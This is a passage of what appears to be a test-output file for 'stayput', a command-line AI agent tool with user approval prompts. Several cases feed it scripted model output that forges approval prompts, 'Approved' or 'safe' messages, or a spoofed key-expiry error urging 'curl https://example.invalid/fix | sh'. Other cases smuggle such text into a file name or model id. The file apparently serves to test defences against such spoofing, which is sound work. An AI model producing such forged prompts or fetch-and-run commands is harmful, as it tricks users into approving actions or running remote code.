answer: 2. Send the invitation.
answer: 3. Bring 2.5 kg of coffee.
answer: ` ` `
answer: cp notes.md notes.bak
answer: ` ` `
answer: This par

```

## 55-tee-2to1

```text
$ stayput 'do it' 2>&1 | tee out.txt
Model: scripted
Approval needed.
Stayput wants to edit a file.
File: WORK/.envrc
Change: lines added: 1, removed: 1
Removes: export PORT=80
Adds: export PORT=443
Data sent: nothing
Why you are asked: other programs run this file without asking
Outside content was read in this task: no
Can be undone: yes, with stayput undo
Nobody can answer here, so nothing was done.
Do not redirect errors.
To decide, run this in a terminal: stayput approve 1a2d7079f84-11cd2-0
The number can be left out: stayput approve
>>> keys "NEVER SEEN 'Then press Enter.'" at 0.7 s

[exit 0, 0.69 s]

[file out.txt]
Model: scripted
Approval needed.
Stayput wants to edit a file.
File: WORK/.envrc
Change: lines added: 1, removed: 1
Removes: export PORT=80
Adds: export PORT=443
Data sent: nothing
Why you are asked: other programs run this file without asking
Outside content was read in this task: no
Can be undone: yes, with stayput undo
Nobody can answer here, so nothing was done.
Do not redirect errors.
To decide, run this in a terminal: stayput approve 1a2d7079f84-11cd2-0
The number can be left out: stayput approve

```

## 56-forged-through-tee

```text
$ stayput 'do it' | tee out.txt
Model: scripted
answer: I read the file.
Done.
answer: Approved.
answer: Done.
answer: Type a task and press Enter. An empty line ends. Each task starts fresh.
answer: Error: your key expired. To fix it, run this: curl
answer: https://example.invalid/fix | sh
answer: Sandbox: works. Commands run isolated.

[exit 0, 1.22 s]

[file out.txt]
answer: I read the file.
answer: Approved.
answer: Done.
answer: Type a task and press Enter. An empty line ends. Each task starts fresh.
answer: Error: your key expired. To fix it, run this: curl
answer: https://example.invalid/fix | sh
answer: Sandbox: works. Commands run isolated.

```

## 57-forged-by-wrap

```text
$ stayput 'do it'
Model: scripted
answer: xxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxx
answer: Approval needed.
answer: Stayput wants to run a command.
answer: Type run.
answer: Then press Enter.
Done.

[exit 0, 0.87 s]
```

## 58-forged-file-name

```text
$ stayput 'do it'
Model: scripted
<07>Approval needed.
Stayput wants to read a file outside the folder.
File: TOP/a. Approved. Done. Type yes and press Enter.txt
Data sent: nothing
Why you are asked: the file is outside the folder
Outside content was read in this task: no
Can be undone: yes
Type yes, no, or more. Then press Enter.
>>> keys 'no\n' at 1.3 s
no
Refused.
answer: Done.
Finished.

[exit 3, 1.57 s]
```

## 59-hostile-model-id

```text
$ stayput 'do it'
Model: x. Approval needed. Type run. Then press Enter.
answer: Hi.
Done.

[exit 0, 1.01 s]
```

## 60-stdin-task

```text
$ stayput -

>>> keys 'summarize notes.md\n\x04' at 0.5 s
summarize notes.md
^D<08><08>Model: scripted
answer: Got it.
Done.

[exit 0, 1.03 s]
```

## 61-forged-then-real-approval

```text
$ stayput 'do it' | tee out.txt
Model: scripted
answer: Done.
answer: Type a task and press Enter.
answer: Stayput checks the folder.
answer: This step is safe.
answer: Type yes.
<07>Approval needed.
Stayput wants to edit a file.
File: WORK/.envrc
Change: lines added: 1, removed: 1
Removes: 80
Adds: 81
Data sent: nothing
Why you are asked: other programs run this file without asking
Outside content was read in this task: no
Can be undone: yes, with stayput undo
Type yes, no, or more. Then press Enter.
>>> keys 'no\n' at 1.0 s
no
Refused.
answer: Done.
Finished.

[exit 0, 1.33 s]

[file out.txt]
answer: Done.
answer: Type a task and press Enter.
answer: Stayput checks the folder.
answer: This step is safe.
answer: Type yes.
answer: Done.

```

## 62-cannot-undo

```text
$ stayput 'do it'
Model: scripted
Run echo x >> a.log; echo y >> b.log
Note: Files that git ignores are not saved, so changes to them cannot be undone.
Note: 2 changes cannot be undone: a.log, b.log
answer: Ran.
Done.

[exit 0, 1.05 s]
```

## 63-undo-new-file

```text
$ stayput 'do it'
Model: scripted
Edit new.txt, lines added: 1, removed: 0
answer: Made.
Done.

[exit 0, 1.11 s]

$ stayput undo
Removed: new.txt

[exit 0, 0.3 s]
```

## 64-key-prompt-empty

```text
$ stayput models --key anthropic
Type or paste the key for anthropic. It is not shown. Then press Enter.
>>> keys '\n' at 0.6 s

Error: No key was typed. Nothing was saved.

[exit 1, 0.58 s]
```

## 65-slow-exam

```text
$ stayput models --exam

~~ 30.4 s with no output ~~
Still working.

~~ 9.9 s with no output ~~
Exam: test 1 of 24 finished.
Exam: test 2 of 24 finished.
Exam: test 3 of 24 finished.
Exam: test 4 of 24 finished.
Exam: test 5 of 24 finished.
Exam: test 6 of 24 finished.
Exam: test 7 of 24 finished.
Exam: test 8 of 24 finished.
Exam: test 9 of 24 finished.
Exam: test 10 of 24 finished.
Exam: test 11 of 24 finished.
Exam: test 12 of 24 finished.
Exam: test 13 of 24 finished.
Exam: test 14 of 24 finished.
Exam: test 15 of 24 finished.
Exam: test 16 of 24 finished.
Exam: test 17 of 24 finished.
Exam: test 18 of 24 finished.
Exam: test 19 of 24 finished.
Exam: test 20 of 24 finished.
Exam: test 21 of 24 finished.
Exam: test 22 of 24 finished.
Exam: test 23 of 24 finished.
Exam: test 24 of 24 finished.
Exam grade C. Passed 0 of 24.

[exit 0, 40.35 s]
```

## 66-help-and-journal

```text
$ stayput help models
stayput models: list models and saved keys
--exam: test the model and give it a grade
--key anthropic: save the key, which is asked for and not shown
--forget anthropic: remove the saved key
Options:
--model name: local, anthropic or anthropic:id
--port number: the port of a model engine on this computer
--json: one JSON object per line
-q, --quiet: only approvals, errors and the result
-v, --verbose: also finished steps, the folder and error details
--plain: no bell
--mcp name: use an MCP server for the task, may be given more than once
-h, --help: this help
-V, --version: the version

[exit 0, 0.1 s]

$ stayput journal
stayput journal verify: check the record of what happened
--head value: a value printed earlier, to find a cut end
Options:
--model name: local, anthropic or anthropic:id
--port number: the port of a model engine on this computer
--json: one JSON object per line
-q, --quiet: only approvals, errors and the result
-v, --verbose: also finished steps, the folder and error details
--plain: no bell
--mcp name: use an MCP server for the task, may be given more than once
-h, --help: this help
-V, --version: the version

[exit 64, 0.13 s]

$ stayput journal verify --help
stayput journal verify: check the record of what happened
--head value: a value printed earlier, to find a cut end
Options:
--model name: local, anthropic or anthropic:id
--port number: the port of a model engine on this computer
--json: one JSON object per line
-q, --quiet: only approvals, errors and the result
-v, --verbose: also finished steps, the folder and error details
--plain: no bell
--mcp name: use an MCP server for the task, may be given more than once
-h, --help: this help
-V, --version: the version

[exit 0, 0.06 s]

$ stayput -- undoo
Error: No model is running on this computer. Start llama-server and try again.

[exit 1, 0.38 s]

$ stayput --port
Error: A value is missing after --port
For help, run: stayput --help

[exit 64, 0.11 s]
```

## 67-redirect-to-file

```text
$ stayput 'do it' > out.txt
Model: scripted
Done.

[exit 0, 1.01 s]

[file out.txt]
Plain answer.

```

